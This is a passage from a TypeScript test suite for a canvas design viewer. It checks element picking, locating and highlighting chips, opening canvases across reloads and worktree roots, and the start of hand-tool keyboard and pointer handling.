      escape(h, { isComposing: true });
      escape(h, { keyCode: 229 });
      escape(h, { target: { tagName: "TEXTAREA", isContentEditable: false } });
      expect(posted(h).filter(m => m.type === "select-parent")).toHaveLength(0);
      escape(h);
      expect(posted(h).filter(m => m.type === "select-parent")).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("Esc in the canvas cancels the pick, whether the canvas answered cancelled or, before its pick-start arrived, sent an Escape key", () => {
    const h = harness();
    try {
      h.select(1);
      const results = started(h);
      picked(h, { cancelled: true });
      expect(results).toHaveBeenCalledExactlyOnceWith({ kind: "cancelled" });
      started(h);
      h.receive({ type: "key", seq: 0, key: "Escape" });
      expect(h.state()).toMatchObject({ picking: false, selection: null });
    } finally { h.controller.dispose(); }
  });

  it("a click on the board margin while picking keeps picking and selects nothing", () => {
    const h = harness();
    try {
      h.select(1);
      started(h);
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0, ctrlKey: false, altKey: false }));
      expect(h.state()).toMatchObject({ picking: true, selection: null });
      expect(posted(h).filter(m => m.type === "clear")).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("keeps the selection and hover seqs apart from the pick seq", () => {
    const h = harness();
    try {
      h.select(1);
      started(h);
      h.host.dispatchEvent(Object.assign(new Event("keydown"), { key: "Alt" }));
      expect(posted(h).at(-1)).toEqual({ type: "hover-alt", alt: true, seq: 1 });
      picked(h, { target: h.target });
      // The pick start's clear took selection seq 2; the pick itself took none, so a click at seq 2 still applies.
      h.select(2, { target: { ...h.target, tag: "em" } });
      expect(h.state().selection?.tag).toBe("em");
      h.controller.pick();
      escape(h);
      escape(h);
      expect(posted(h).filter(m => m.type === "clear")).toEqual([{ type: "clear", seq: 2 }, { type: "clear", seq: 3 }]);
      expect(picks(h).filter(m => m.type === "pick-start").map(m => m.seq)).toEqual([1, 3]);
    } finally { h.controller.dispose(); }
  });

  it("keeps picking across a reload and applies it to the new document after its first layout", () => {
    const h = harness();
    try {
      const results = started(h);
      const old = h.current();
      h.controller.command("reload");
      expect(h.state().picking).toBe(true);
      expect(picks(h)).toEqual([]);
      picked(h, { target: h.target }, old);
      expect(results).not.toHaveBeenCalled();
      h.layout({ document: "doc2" });
      expect(picks(h)).toEqual([{ type: "pick-start", document: "doc2", seq: 1 }]);
      picked(h, { target: h.target, document: "doc2" });
      expect(results).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({ kind: "picked" }));
    } finally { h.controller.dispose(); }
  });

  it("keeps picking when the canvas moves with the same id", () => {
    const h = harness();
    try {
      const results = started(h);
      const moved = { ...h.row, path: ".doan/canvases/flows/a.html", url: "http://localhost/t/k/f/.doan/canvases/flows/a.html" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [moved, h.other] }]);
      expect(h.state().picking).toBe(true);
      h.layout({ href: moved.url, document: "doc2" });
      expect(picks(h)).toEqual([{ type: "pick-start", document: "doc2", seq: 1 }]);
      picked(h, { target: h.target, href: moved.url, document: "doc2" });
      expect(results).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({ kind: "picked" }));
    } finally { h.controller.dispose(); }
  });

  it("cancels when a reload never lays out, or lays out a page the list doesn't have", () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      const results = started(h);
      h.controller.command("reload");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      expect(h.state()).toMatchObject({ status: "failed", picking: false });
      expect(results).toHaveBeenCalledExactlyOnceWith({ kind: "cancelled" });
      h.controller.command("reload");
      h.layout({ document: "doc2" });
      expect(h.controller.pick()).toBe(true);
      h.controller.command("reload");
      h.layout({ href: "http://localhost/t/k/f/.doan/canvases/unlisted.html", document: "doc3" });
      expect(h.state()).toMatchObject({ unlisted: true, picking: false });
      expect(results).toHaveBeenCalledTimes(2);
    } finally { h.controller.dispose(); }
  });

  it("cancels when another canvas id takes the same path", () => {
    const h = harness();
    try {
      const results = started(h);
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [{ ...h.row, id: "z" }, h.other] }]);
      expect(h.state().picking).toBe(false);
      expect(results).toHaveBeenCalledExactlyOnceWith({ kind: "cancelled" });
    } finally { h.controller.dispose(); }
  });

  it("cancels on leaving the canvas: another canvas, an in-canvas link, the Overview or another screen", () => {
    const h = harness();
    try {
      const results = started(h);
      h.controller.openCanvas("/repo", h.other);
      expect(h.state().picking).toBe(false);
      h.layout({ href: h.other.url, document: "b" });
      expect(h.controller.pick()).toBe(true);
      h.current().contentWindow.postMessage.mockClear();
      h.layout({ href: h.row.url, document: "linked" });
      expect(h.state().picking).toBe(false);
      // The linked page's script starts its pick seq again at 0: it gets no cancel, and the next pick starts at 1.
      expect(h.controller.pick()).toBe(true);
      expect(picks(h)).toEqual([{ type: "pick-start", document: "linked", seq: 1 }]);
      h.controller.cancelPick();
      expect(h.controller.pick()).toBe(true);
      h.controller.showOverview();
      expect(h.state().picking).toBe(false);
      h.controller.openCanvas("/repo", h.row);
      h.layout({ document: "again" });
      expect(h.controller.pick()).toBe(true);
      h.controller.setWorkspaceActive(false);
      expect(h.state().picking).toBe(false);
      expect(results).toHaveBeenCalledTimes(5);
      expect(results.mock.calls.every(([result]) => result.kind === "cancelled")).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("does not start without a shown canvas", () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      h.controller.command("reload");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      expect(h.controller.pick()).toBe(false);
      h.controller.showOverview();
      expect(h.controller.pick()).toBe(false);
      expect(h.state().picking).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("does not call back after disposal or once the callback is removed", () => {
    const h = harness();
    const results = vi.fn();
    const off = h.controller.onPicked(results);
    h.controller.pick();
    off();
    h.controller.cancelPick();
    expect(results).not.toHaveBeenCalled();
    h.controller.onPicked(results);
    h.controller.pick();
    h.controller.dispose();
    expect(results).not.toHaveBeenCalled();
  });
  it("a picked element or frame outside every frame is not a chip, and picking goes on", () => {
    const h = harness();
    try {
      const results = started(h);
      const { frame: _frame, frameIndex: _index, ...loose } = h.target;
      picked(h, { target: loose });
      expect(results).not.toHaveBeenCalled();
      expect(h.state().picking).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("keeps clicks off the canvas until it acknowledges the pick-start, so a click in between selects nothing", () => {
    const h = harness();
    try {
      h.select(1);
      h.send.mockClear();
      started(h);
      expect(h.current().style.pointerEvents).toBe("none");
      // A click in between lands on the board instead of the canvas: picking goes on and nothing is selected. The
      // one clear and the one null to main are the pick start's.
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0, ctrlKey: false, altKey: false }));
      expect(h.state()).toMatchObject({ picking: true, selection: null });
      expect(h.send).toHaveBeenCalledExactlyOnceWith([]);
      expect(posted(h).filter(m => m.type === "clear" || m.type === "select-anchor")).toEqual([{ type: "clear", seq: 2 }]);
      // An acknowledgement for another pick or document does not open the canvas.
      acked(h, { pick: 0 });
      acked(h, { document: "other" });
      expect(h.current().style.pointerEvents).toBe("none");
      acked(h);
      expect(h.current().style.pointerEvents).toBe("");
      h.controller.cancelPick();
      expect(h.current().style.pointerEvents).toBe("");
    } finally { h.controller.dispose(); }
  });

  it("a cancel before the canvas acknowledged the start opens the canvas to clicks again", () => {
    const h = harness();
    try {
      started(h);
      h.controller.cancelPick();
      expect(h.current().style.pointerEvents).toBe("");
      expect(picks(h).at(-1)).toEqual({ type: "pick-cancel", document: "doc", seq: 2 });
      acked(h);
      expect(h.current().style.pointerEvents).toBe("");
      expect(h.state().picking).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("a reloaded canvas stays closed to clicks until its own document acknowledges the new pick-start", () => {
    const h = harness();
    try {
      started(h);
      acked(h);
      h.controller.command("reload");
      expect(h.current().style.pointerEvents).toBe("none");
      h.layout({ document: "doc2" });
      expect(h.current().style.pointerEvents).toBe("none");
      acked(h, { document: "doc2" });
      expect(h.current().style.pointerEvents).toBe("");
    } finally { h.controller.dispose(); }
  });

  it("re-arms on a new document at the same URL in the same iframe and drops the old document's late replies", () => {
    const h = harness();
    try {
      const results = started(h);
      acked(h);
      const frame = h.current();
      // The canvas's own location.reload(): same iframe and href, new document token.
      h.layout({ document: "doc2" });
      expect(h.current()).toBe(frame);
      expect(h.state().picking).toBe(true);
      expect(picks(h).at(-1)).toEqual({ type: "pick-start", document: "doc2", seq: 1 });
      expect(h.current().style.pointerEvents).toBe("none");
      picked(h, { target: h.target });
      acked(h);
      expect(results).not.toHaveBeenCalled();
      expect(h.current().style.pointerEvents).toBe("none");
      acked(h, { document: "doc2" });
      picked(h, { target: h.target, document: "doc2" });
      expect(results).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({ kind: "picked" }));
      expect(picks(h).at(-1)).toEqual({ type: "pick-cancel", document: "doc2", seq: 2 });
    } finally { h.controller.dispose(); }
  });
  // Mirrors canvasScript.ts `command`: another document token, or a seq not newer than the last taken,
  // changes nothing and gets no acknowledgement. `token` is the iframe's current document.
  const scriptSide = (h: ReturnType<typeof selectionHarness>) => {
    let seen = 0, pickSeq = 0, token = "", picking: number | null = null;
    const pump = () => {
      const calls = h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
      for (const command of calls.slice(seen)) {
        if (command.type !== "pick-start" && command.type !== "pick-cancel") continue;
        if (command.document !== token || (command.seq as number) <= pickSeq) continue;
        pickSeq = command.seq as number;
        picking = command.type === "pick-start" ? pickSeq : null;
        if (picking !== null) h.receive({ type: "pick-started", document: token, pick: picking });
      }
      seen = calls.length;
    };
    return {
      // A new document in the iframe starts its pick channel again.
      document(next: string) { token = next; pickSeq = 0; picking = null; seen = h.current().contentWindow.postMessage.mock.calls.length; },
      pump,
      picking: () => picking,
    };
  };

  it("a late load of the same document keeps the pick: no second start, and clicks stay open to the canvas", () => {
    const h = harness();
    try {
      const script = scriptSide(h);
      script.document("doc");
      const results = started(h);
      script.pump();
      expect(h.current().style.pointerEvents).toBe("");
      // Subresources such as images finish after the first layout: the iframe's load comes late and asks for a measure.
      h.current().dispatchEvent(new Event("load"));
      h.layout({ document: "doc" });
      script.pump();
      expect(picks(h).filter(m => m.type === "pick-start")).toEqual([{ type: "pick-start", document: "doc", seq: 1 }]);
      expect(h.current().style.pointerEvents).toBe("");
      expect(script.picking()).toBe(1);
      picked(h, { target: h.target });
      expect(results).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({ kind: "picked" }));
    } finally { h.controller.dispose(); }
  });

  it("after a reload, that document's own late load keeps its pick", () => {
    const h = harness();
    try {
      const script = scriptSide(h);
      const results = started(h);
      h.controller.command("reload");
      script.document("doc2");
      h.layout({ document: "doc2" });
      script.pump();
      expect(h.current().style.pointerEvents).toBe("");
      h.current().dispatchEvent(new Event("load"));
      h.layout({ document: "doc2" });
      script.pump();
      expect(picks(h).filter(m => m.type === "pick-start")).toEqual([{ type: "pick-start", document: "doc2", seq: 1 }]);
      expect(h.current().style.pointerEvents).toBe("");
      picked(h, { target: h.target, document: "doc2" });
      expect(results).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({ kind: "picked" }));
    } finally { h.controller.dispose(); }
  });

  it("a new token in the same iframe after a load still restarts the pick on the new document", () => {
    const h = harness();
    try {
      const script = scriptSide(h);
      script.document("doc");
      started(h);
      script.pump();
      h.current().dispatchEvent(new Event("load"));
      script.document("doc2");
      h.layout({ document: "doc2" });
      script.pump();
      expect(picks(h).filter(m => m.type === "pick-start").at(-1)).toEqual({ type: "pick-start", document: "doc2", seq: 1 });
      expect(h.current().style.pointerEvents).toBe("");
      expect(script.picking()).toBe(1);
    } finally { h.controller.dispose(); }
  });
});

describe("chip locate", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  const query = (h: ReturnType<typeof selectionHarness>) => h.current().contentWindow.postMessage.mock.calls.map(c => c[0]).filter(c => c.type === "anchors-query").at(-1);
  const answer = (h: ReturnType<typeof selectionHarness>, candidates: Record<string, unknown>, rects: Record<string, unknown>[] = [{ node: "n1", x: 40, y: 3000, width: 200, height: 100 }]) => {
    const q = query(h);
    h.receive({ type: "anchors", document: "doc", generation: q.generation, request: q.request, revision: 1, width: 600, selectionSeq: 0, selected: null,
      results: [{ id: q.targets[0].id, candidates }], rects });
  };
  const loaded = () => {
    const h = selectionHarness();
    h.layout({ document: "doc" });
    h.select(1);
    h.send.mockClear();
    return h;
  };

  it("moves the view to an element and highlights it for 1.2 s, without selecting", () => {
    vi.useFakeTimers();
    const h = loaded();
    try {
      const selection = h.state().selection;
      const settled = vi.fn();
      const before = h.controller.currentView();
      expect(h.controller.locate({ element: { doanId: "pay", selector: "#pay" } }, settled)).toBe(true);
      expect(query(h).targets).toEqual([{ id: expect.any(String), doanId: "pay", selector: "#pay" }]);
      answer(h, { doanId: ["n1"], selector: ["n1"] });
      expect(settled).toHaveBeenCalledExactlyOnceWith("shown");
      // An element keeps the scale and is centred.
      expect(h.controller.currentView()).toEqual(elementView({ x: 40, y: 3000, width: 200, height: 100 }, { width: 800, height: 600 }, FIT_INSET, before));
      expect(h.markOf("jump-highlight")?.hidden).toBe(false);
      expect(h.state().selection).toEqual(selection);
      expect(h.send).not.toHaveBeenCalled();
      expect(h.current().contentWindow.postMessage.mock.calls.some(c => c[0].type === "select-anchor" || c[0].type === "clear")).toBe(false);
      vi.advanceTimersByTime(1199);
      expect(h.markOf("jump-highlight")?.hidden).toBe(false);
      vi.advanceTimersByTime(1);
      expect(h.markOf("jump-highlight")?.hidden).toBe(true);
      const after = h.controller.currentView();
      h.controller.wheel({ dx: 10, dy: 0, ctrl: false, meta: false, deltaMode: 0 }, { x: 0, y: 0 });
      const q = query(h);
      h.receive({ type: "anchors", document: "doc", generation: q.generation, request: q.request, revision: 2, width: 600, selectionSeq: 0, selected: null,
        results: [{ id: q.targets[0].id, candidates: { doanId: ["n1"], selector: ["n1"] } }], rects: [{ node: "n1", x: 40, y: 3000, width: 200, height: 100 }] });
      expect(h.controller.currentView()).not.toEqual(after);
      expect(settled).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); }
  });

  it("an element with only a doan id asks without a selector and is found by that id", () => {
    const h = loaded();
    try {
      const settled = vi.fn();
      expect(h.controller.locate({ element: { doanId: "pay" } }, settled)).toBe(true);
      expect(query(h).targets).toEqual([{ id: expect.any(String), doanId: "pay" }]);
      expect(Object.keys(query(h).targets[0])).not.toContain("selector");
      answer(h, { doanId: ["n1"] });
      expect(settled).toHaveBeenCalledExactlyOnceWith("shown");
    } finally { h.controller.dispose(); }
  });

  it("outlines a found but hidden target with a dashed outline of its own box, and a visible one with the solid outline", () => {
    const h = loaded();
    try {
      const hiddenSettled = vi.fn();
      h.controller.locate({ element: { doanId: "clipped" } }, hiddenSettled);
      answer(h, { doanId: ["n1"] }, [{ node: "n1", x: 240, y: 80, width: 120, height: 60, clip: { x: 0, y: 0, width: 100, height: 100 } }]);
      expect(hiddenSettled).toHaveBeenCalledExactlyOnceWith("shown");
      const hiddenMark = h.markOf("jump-highlight");
      expect(hiddenMark?.className).toBe("mark jump-highlight jump-hidden");

      const visibleSettled = vi.fn();
      h.controller.locate({ element: { doanId: "shown" } }, visibleSettled);
      answer(h, { doanId: ["n2"] }, [{ node: "n2", x: 20, y: 80, width: 120, height: 60, clip: { x: 0, y: 0, width: 100, height: 100 } }]);
      expect(visibleSettled).toHaveBeenCalledExactlyOnceWith("shown");
      const visibleMark = h.marks.filter(mark => mark.className.split(" ").includes("jump-highlight")).at(-1);
      expect(visibleMark?.className).toBe("mark jump-highlight");
    } finally { h.controller.dispose(); }
  });

  it("a doan id carried by two elements, or by none, is missing when there is no selector to fall back on", () => {
    const h = loaded();
    try {
      const twice = vi.fn();
      h.controller.locate({ element: { doanId: "pay" } }, twice);
      answer(h, { doanId: ["n1", "n2"] }, [{ node: "n1", x: 0, y: 0, width: 1, height: 1 }, { node: "n2", x: 5, y: 5, width: 1, height: 1 }]);
      expect(twice).toHaveBeenCalledExactlyOnceWith("missing");
      const none = vi.fn();
      h.controller.locate({ element: { doanId: "pay" } }, none);
      answer(h, { doanId: [] });
      expect(none).toHaveBeenCalledExactlyOnceWith("missing");
    } finally { h.controller.dispose(); }
  });

  it("a frame chip finds its frame by id and moves as picking the frame in the drawer does", () => {
    const h = loaded();
    try {
      const settled = vi.fn();
      const before = h.controller.currentView();
      h.controller.locate({ frame: { id: "hero" } }, settled);
      expect(query(h).targets).toEqual([{ id: expect.any(String), frame: "hero" }]);
      answer(h, { frame: ["n1"] });
      expect(settled).toHaveBeenCalledExactlyOnceWith("shown");
      expect(h.controller.currentView()).toEqual(fitFrame({ x: 40, y: 3000, width: 200, height: 100 }, { width: 800, height: 600 }, FIT_INSET, before));
    } finally { h.controller.dispose(); }
  });

  it("an element larger than the view is zoomed out to fit whole", () => {
    const h = loaded();
    try {
      const before = h.controller.currentView();
      h.controller.locate({ element: { selector: "#big" } }, vi.fn());
      const big = { x: 0, y: 0, width: 4000, height: 3000 };
      answer(h, { selector: ["n1"] }, [{ node: "n1", ...big }]);
      const view = h.controller.currentView();
      expect(view).toEqual(elementView(big, { width: 800, height: 600 }, FIT_INSET, before));
      expect(view.scale).toBeLessThan(before.scale);
    } finally { h.controller.dispose(); }
  });

  it("a point shows a 12 px ring at its offset in the frame for 1.2 s", () => {
    vi.useFakeTimers();
    const h = loaded();
    try {
      const settled = vi.fn();
      h.controller.locate({ frame: { id: "shipping" }, point: { frameId: "shipping", dx: 20, dy: 30 } }, settled);
      expect(query(h).targets).toEqual([{ id: expect.any(String), frame: "shipping" }]);
      answer(h, { frame: ["n1"] }, [{ node: "n1", x: 100, y: 200, width: 400, height: 300 }]);
      expect(settled).toHaveBeenCalledExactlyOnceWith("shown");
      const view = h.controller.currentView();
      const ring = h.markOf("jump-point");
      expect(ring?.hidden).toBe(false);
      const center = { x: view.x + 120 * view.scale, y: view.y + 230 * view.scale };
      expect(ring?.style).toMatchObject({ left: `${center.x - 6}px`, top: `${center.y - 6}px`, width: "12px", height: "12px" });
      expect(view).toEqual(elementView({ x: 120, y: 230, width: 0, height: 0 }, { width: 800, height: 600 }, FIT_INSET, view));
      vi.advanceTimersByTime(1199);
      expect(ring?.hidden).toBe(false);
      vi.advanceTimersByTime(1);
      expect(ring?.hidden).toBe(true);
      expect(h.send).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("reports a target that is gone or ambiguous as missing, and no answer as a timeout, and leaves the view", () => {
    vi.useFakeTimers();
    const h = loaded();
    try {
      const before = h.controller.currentView();
      const settled = vi.fn();
      h.controller.locate({ element: { doanId: "pay", selector: "#pay" } }, settled);
      answer(h, { doanId: [], selector: ["n1", "n2"] }, [{ node: "n1", x: 0, y: 0, width: 1, height: 1 }, { node: "n2", x: 0, y: 0, width: 1, height: 1 }]);
      expect(settled).toHaveBeenLastCalledWith("missing");
      h.controller.locate({ frame: { id: "gone" }, point: { frameId: "gone", dx: 1, dy: 1 } }, settled);
      answer(h, { frame: [] }, []);
      expect(settled).toHaveBeenLastCalledWith("missing");
      h.controller.locate({ frame: { id: "hero" } }, settled);
      vi.advanceTimersByTime(MEASURE_ANSWER_MS - 1);
      expect(settled).toHaveBeenCalledTimes(2);
      vi.advanceTimersByTime(1);
      expect(settled).toHaveBeenCalledTimes(3);
      // No answer is not proof the target is gone: it is reported apart from a real empty or duplicate reply.
      expect(settled).toHaveBeenLastCalledWith("timeout");
      expect(h.controller.currentView()).toEqual(before);
      expect(h.markOf("jump-highlight")).toBeUndefined();
    } finally { h.controller.dispose(); }
  });

  it("a newer locate replaces an older one, and a reload drops one in flight", () => {
    vi.useFakeTimers();
    const h = loaded();
    try {
      const first = vi.fn(), second = vi.fn();
      h.controller.locate({ frame: { id: "intro" } }, first);
      h.controller.locate({ frame: { id: "hero" } }, second);
      answer(h, { frame: ["n1"] });
      expect(first).not.toHaveBeenCalled();
      expect(second).toHaveBeenCalledExactlyOnceWith("shown");
      const third = vi.fn();
      h.controller.locate({ frame: { id: "hero" } }, third);
      h.controller.command("reload");
      vi.advanceTimersByTime(MEASURE_ANSWER_MS);
      expect(third).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("is unavailable while no canvas document is shown", () => {
    const h = selectionHarness();
    try {
      // The harness's first layout carries no document token, so the canvas can't be asked yet.
      expect(h.controller.locate({ frame: { id: "hero" } }, vi.fn())).toBe(false);
      h.layout({ document: "doc" });
      h.controller.command("reload");
      expect(h.controller.locate({ frame: { id: "hero" } }, vi.fn())).toBe(false);
    } finally { h.controller.dispose(); }
  });
});

// The waiting element lives like Quick Open's waiting frame, tied to its root and canvas.
describe("reply chip open", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  const queries = (h: ReturnType<typeof selectionHarness>) => h.frames.flatMap(frame => frame.contentWindow.postMessage.mock.calls.map(c => c[0]).filter(c => c.type === "anchors-query"));
  const asked = (h: ReturnType<typeof selectionHarness>) => queries(h).flatMap(q => q.targets.map((t: { doanId?: string }) => t.doanId));
  const answer = (h: ReturnType<typeof selectionHarness>, candidates: Record<string, unknown>, document: string) => {
    const q = queries(h).at(-1);
    h.receive({ type: "anchors", href: h.other.url, document, generation: q.generation, request: q.request, revision: 1, width: 600, selectionSeq: 0, selected: null,
      results: [{ id: q.targets[0].id, candidates }], rects: [{ node: "n1", x: 40, y: 3000, width: 200, height: 100 }] });
  };

  it("locates an element after the opened canvas's first layout, by its doan id alone, without selecting it", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      const opened = vi.fn();
      h.controller.openCanvas("/repo", h.other, { element: "pay" }, { opened });
      expect(opened).toHaveBeenCalledOnce();
      expect(queries(h)).toEqual([]);
      const before = h.controller.currentView();
      h.layout({ href: h.other.url, document: "doc-b" });
      expect(queries(h).at(-1).targets).toEqual([{ id: expect.any(String), doanId: "pay" }]);
      answer(h, { doanId: ["n1"] }, "doc-b");
      expect(h.controller.currentView()).not.toEqual(before);
      expect(h.markOf("jump-highlight")?.hidden).toBe(false);
      expect(h.state().selection).toBeNull();
      h.layout({ href: h.other.url, document: "doc-b" });
      expect(queries(h)).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("an element the canvas does not have leaves the canvas open and the view where the open put it", () => {
    const h = selectionHarness();
    try {
      h.controller.openCanvas("/repo", h.other, { element: "gone" });
      h.layout({ href: h.other.url, document: "doc-b" });
      const fitted = h.controller.currentView();
      answer(h, { doanId: [] }, "doc-b");
      expect(h.controller.currentView()).toEqual(fitted);
      expect(h.state().open).toMatchObject({ folder: "/repo", canvas: h.other.path });
    } finally { h.controller.dispose(); }
  });

  it("the last request wins: opening C while B waits drops B's element", () => {
    const h = selectionHarness();
    try {
      h.controller.openCanvas("/repo", h.other, { element: "b-el" });
      h.controller.openCanvas("/repo", h.row, { element: "c-el" });
      h.layout({ document: "doc-c" });
      expect(asked(h)).toEqual(["c-el"]);
      h.controller.openCanvas("/repo", h.other, { element: "b-el" });
      h.controller.openCanvas("/repo", h.row, { frame: "hero" });
      h.layout({ document: "doc-c2" });
      expect(asked(h)).toEqual(["c-el"]);
      expect(h.state().currentFrame).toBe(1);
    } finally { h.controller.dispose(); }
  });

  it("a move before the first layout drops the waiting element: the Overview, another canvas with no target, a person's conversation choice", () => {
    for (const leave of [
      (h: ReturnType<typeof selectionHarness>) => h.controller.showOverview(),
      (h: ReturnType<typeof selectionHarness>) => h.controller.openCanvas("/repo", h.row),
      (h: ReturnType<typeof selectionHarness>) => h.controller.dropPendingLocate(),
    ]) {
      const h = selectionHarness();
      try {
        h.controller.openCanvas("/repo", h.other, { element: "pay" });
        leave(h);
        h.controller.openCanvas("/repo", h.other);
        h.layout({ href: h.other.url, document: "doc-b" });
        expect(asked(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    }
  });

  it("a load that fails or a row without a width drops the waiting element", () => {
    vi.useFakeTimers();
    const h = selectionHarness();
    try {
      h.controller.openCanvas("/repo", h.other, { element: "pay" });
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      expect(h.state().status).toBe("failed");
      h.layout({ href: h.other.url, document: "doc-b" });
      expect(asked(h)).toEqual([]);
      const { width: _width, ...noWidth } = h.row;
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [noWidth, h.other] }]);
      h.controller.openCanvas("/repo", noWidth, { element: "pay" });
      expect(h.state().status).toBe("noWidth");
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 2, canvases: [h.row, h.other] }]);
      h.layout({ document: "doc-a" });
      expect(asked(h)).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  // POSTMORTEM 2026-11-01: worktrees share canvas ids and paths. A root change always loads afresh, dropping the
  // wait, so this cannot fail on locatePending's root check, which guards a future path without a fresh load.
  it("two roots with the same canvas: another root's open drops the waiting element instead of locating in it", () => {
    const h = selectionHarness();
    try {
      const twin = { ...h.other, url: "http://localhost/t/k/g/.doan/canvases/b.html" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, h.other] }, { path: "/twin", kind: "list", servedRev: 0, canvases: [twin] }]);
      h.controller.openCanvas("/repo", h.other, { element: "pay" });
      h.controller.openCanvas("/twin", twin);
      h.layout({ href: twin.url, document: "doc-twin" });
      expect(h.state().open).toMatchObject({ folder: "/twin", canvas: twin.path });
      expect(asked(h)).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  // The waiting element is tied to the canvas path, so a move before the first layout must carry it.
  it("a canvas moved (same id) before its first layout still locates the waiting element, and keeps a waiting frame too", () => {
    const h = selectionHarness();
    try {
      const moved = { ...h.other, path: ".doan/canvases/flows/b.html", url: "http://localhost/t/k/f/.doan/canvases/flows/b.html" };
      h.controller.openCanvas("/repo", h.other, { element: "pay" });
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, moved] }]);
      expect(h.state().open).toMatchObject({ folder: "/repo", canvas: moved.path });
      h.layout({ href: moved.url, document: "doc-moved" });
      expect(asked(h)).toEqual(["pay"]);
      const found = vi.fn();
      const back = { ...moved, path: h.other.path, url: h.other.url };
      h.controller.openCanvas("/repo", h.row);
      h.controller.openCanvas("/repo", moved, { frame: "hero" }, { found });
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, back] }]);
      h.layout({ href: back.url, document: "doc-back" });
      expect(found).toHaveBeenCalledExactlyOnceWith(true);
    } finally { h.controller.dispose(); }
  });

  it("on the canvas already shown, an element locates at once; while it still loads, after its first layout", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc-a" });
      h.controller.openCanvas("/repo", h.row, { element: "now" });
      expect(asked(h)).toEqual(["now"]);
      h.controller.openCanvas("/repo", h.other);
      h.controller.openCanvas("/repo", h.other, { element: "later" });
      expect(asked(h)).toEqual(["now"]);
      h.layout({ href: h.other.url, document: "doc-b" });
      expect(asked(h)).toEqual(["now", "later"]);
    } finally { h.controller.dispose(); }
  });
});

// The board iframe stays out of the Tab order, or Tab walks into the draft's controls and scrolls the area.
it("keeps the board iframe out of the Tab order", () => {
  const { current } = selectionHarness();
  expect((current() as unknown as { tabIndex?: number }).tabIndex).toBe(-1);
  vi.unstubAllGlobals();
});
it("clips the canvas area instead of letting a focus scroll it", async () => {
  const { readFileSync } = await import("node:fs");
  const css = readFileSync(new URL("./styles.css", import.meta.url), "utf8");
  expect(css).toMatch(/\.doan-canvas-panel > \.area \{[^}]*overflow: clip;/);
});

describe("hand tool", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  const keyEvent = (type: "keydown" | "keyup", code: string, over: Record<string, unknown> = {}) => {
    const { target, ...rest } = over;
    const key = code === "Space" ? " " : code === "Escape" ? "Escape" : code.slice(3).toLowerCase();
    const event = Object.assign(new Event(type, { cancelable: true }), { code, key, ...rest });
    // dispatchEvent sets `target` to the host; a key from a field or a control keeps it.
    if (target !== undefined) Object.defineProperty(event, "target", { get: () => target });
    return event;
  };
  const press = (h: H, code: string, over?: Record<string, unknown>) => { const event = keyEvent("keydown", code, over); h.host.dispatchEvent(event); return event; };
  const release = (h: H, code: string, over?: Record<string, unknown>) => { const event = keyEvent("keyup", code, over); h.host.dispatchEvent(event); return event; };
  const pointer = (h: H, type: string, over: Record<string, unknown> = {}) => {
    const event = Object.assign(new Event(type, { cancelable: true }), { button: 0, buttons: 1, pointerId: 1, clientX: 0, clientY: 0, ...over });
    h.layer.dispatchEvent(event);
    return event;
  };
  // A mouse click must not draw the Canvas region's focus ring: the app does not see a click inside the
  // canvas iframe, so Chromium would treat the focus as keyboard focus.
  const CLICK_FOCUS = { preventScroll: true, focusVisible: false };
  const shown = (h: H) => !h.layer.hidden;
  const grabbing = (h: H) => "grabbing" in h.layer.dataset;
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  // A Hand press asks the canvas whether it is on text and pans once the answer says it is not.
  const offText = (h: H) => h.receive({ type: "text-hit", document: "doc", probe: posted(h).filter(m => m.type === "text-press").at(-1)!.probe, hit: false });
  const translate = (h: H) => /translate\((-?[\d.]+)px, (-?[\d.]+)px\)/.exec(h.board.style.transform)!.slice(1).map(Number);
  const canvasKey = (h: H, key: string, over: Record<string, unknown> = {}) => h.receive({ type: "key", key, seq: 0, ...over });
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  // What the canvas answers to the Frames drawer's pick-frame: the frame itself, with no element.
